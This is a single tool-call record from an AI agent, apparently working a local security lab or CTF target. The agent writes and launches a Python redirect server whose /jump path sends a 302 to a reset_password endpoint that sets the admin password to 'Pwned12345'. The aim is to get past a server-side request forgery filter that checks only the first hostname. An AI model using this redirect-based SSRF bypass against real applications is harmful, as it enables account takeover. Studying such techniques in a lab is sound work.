# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用本地受控域名做 302 跳转绕过：DNS/重定向后应用可能只校验首次 hostname","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/redirect_srv.py \u003c\u003c 'EOF'\nfrom http.server import BaseHTTPRequestHandler, HTTPServer\nclass H(BaseHTTPRequestHandler):\n    def do_GET(self):\n        if self.path.startswith('/jump'):\n            self.send_response(302)\n            self.send_header('Location', 'http://127.0.0.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345')\n            self.end_headers()\n        else:\n            self.send_response(200)\n            self.send_header('Content-Type', 'image/png')\n            self.end_headers()\n            self.wfile.write(b'\\x89PNG\\r\\n\\x1a\\n' + b'A'*100)\n    def log_message(self, *a):\n        print(self.path, flush=True)\nHTTPServer(('127.0.0.1', 5555), H).serve_forever()\nEOF\npkill -f 'http.server 5555' 2\u003e/dev/null; nohup python3 /tmp/redirect_srv.py \u003e /tmp/redirect_srv.log 2\u003e\u00261 \u0026 sleep 1; curl -s -o /dev/null -w '%{http_code} %{redirect_url}' http://127.0.0.1:5555/jump","timeout":15},"identifier":"start_redirect_server"}
```

